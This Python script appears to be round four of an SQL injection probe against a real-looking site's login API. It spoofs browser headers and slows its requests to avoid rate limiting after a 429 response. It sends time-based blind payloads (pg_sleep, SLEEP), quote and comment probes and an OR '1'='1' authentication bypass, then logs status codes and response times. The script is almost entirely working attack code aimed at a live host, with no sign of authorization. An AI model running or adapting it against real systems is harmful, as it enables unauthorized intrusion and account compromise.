#!/usr/bin/env python3
# SQLi probe round4 (245726): nonoai /api/auth/login slow pacing (after 429 cooldown)
import json, time, subprocess
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
OUTF='sqli245726_out.txt'
lines=[]
def w(s):
    print(s, flush=True); lines.append(s)
    try: open(OUTF,'w').write("\n".join(lines)+"\n")
    except Exception: pass

def curl(method, url, data=None, headers=None, timeout=30):
    cmd=['curl','-sS','-m',str(timeout),'-X',method,'-H','User-Agent: '+UA,'-w','\n__META__ %{http_code} %{time_total}']
    if data is not None:
        cmd += ['-H','Content-Type: application/json','--data-binary', json.dumps(data)]
    for h in (headers or []): cmd += ['-H',h]
    cmd.append(url)
    t0=time.time()
    try:
        r=subprocess.run(cmd,capture_output=True,timeout=timeout+15)
        out=r.stdout.decode('utf-8','replace')
    except Exception as e:
        return -1, repr(e), time.time()-t0
    if '\n__META__ ' in out:
        body,_,meta=out.rpartition('\n__META__ ')
        p=meta.split()
        code=int(p[0]) if p and p[0].isdigit() else 0
        dt=float(p[1]) if len(p)>1 else 0.0
        return code, body.strip()[:300], dt
    return -2, out[:300], time.time()-t0

N='https://nonoai.ai'
HDR=['Origin: '+N,'Referer: '+N+'/']
w("SQLI245726 R4 START " + time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime()))
time.sleep(35)
tests=[
 ('base','admin','x'),
 ('quote',"zz'",'x'),
 ('dq','admin" -- ','x'),
 ('pg_sleep',"admin' AND (SELECT 1 FROM pg_sleep(2)) IS NOT NULL -- ",'x'),
 ('mysql_sleep',"admin' AND SLEEP(2) -- ",'x'),
 ('pw_sleep','admin',"x' AND (SELECT 1 FROM pg_sleep(2)) IS NOT NULL -- "),
 ('comment',"admin' -- ",'x'),
 ('or_true',"' OR '1'='1' -- ",'x'),
]
for tag,u,p in tests:
    st,b,dt=curl('POST', N+'/api/auth/login', data={'username':u,'password':p}, headers=HDR)
    w(f"[{tag}] {st} {dt:.2f}s :: {b[:250]!r}")
    time.sleep(6)
w("SQLI245726 DONE " + time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime()))
